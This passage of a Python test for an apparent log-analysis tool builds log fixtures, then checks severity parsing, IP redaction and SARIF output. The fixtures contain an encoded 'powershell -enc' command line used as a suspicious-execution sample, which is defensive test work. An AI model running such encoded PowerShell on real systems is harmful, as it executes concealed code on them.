    b64_ps = base64.b64encode(long_ps.encode("utf-16-le")).decode("ascii")
    csv_file.write_text(
        "TimeCreated,Id,Level,ProviderName,Message\n"
        '2026-12-08T08:00:00Z,7001,5,TraceProvider,"Verbose diag, with comma"\n'
        f'2026-12-08T08:00:05Z,4688,2,Microsoft-Windows-Security-Auditing,"powershell -enc {b64_ps}"\n',
        encoding="utf-8",
    )
    parsed_rows = [entry for _, entry in iter_parse_file(csv_file) if entry is not None]
    assert parsed_rows[0].severity == Severity.DEBUG
    assert parsed_rows[0].raw_line.endswith('"Verbose diag, with comma"')

    sub_dir = tmp_path / "nested_logs"
    sub_dir.mkdir()
    nested_log = sub_dir / "triage.log"
    nested_log.write_text(
        "2026-12-08T08:00:10Z winhost ps[1]: powershell -enc " + b64_ps + "\n"
        + ("2026-12-08T08:00:12Z winhost sec[2]: " + ("B" * 165) + " error at 203.0.113.44 failed\n") * 6,
        encoding="utf-8",
    )
    summary = analyze_paths([nested_log])
    for item in summary.sample_timeline:
        assert "203.0.113.77" not in item["message"]
        assert "[REDACT" not in item["message"].replace("[REDACTED-IP]", "")
    for err in summary.top_errors:
        assert "203.0.113.44" not in err["signature"]
        assert "[REDACT" not in err["signature"].replace("[REDACTED-IP]", "")

    sarif = render_sarif_report(summary)
    assert sarif["runs"][0]["results"]
    for res in sarif["runs"][0]["results"]:
        uri = res["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
        assert "\\" not in uri
        assert "/" in uri


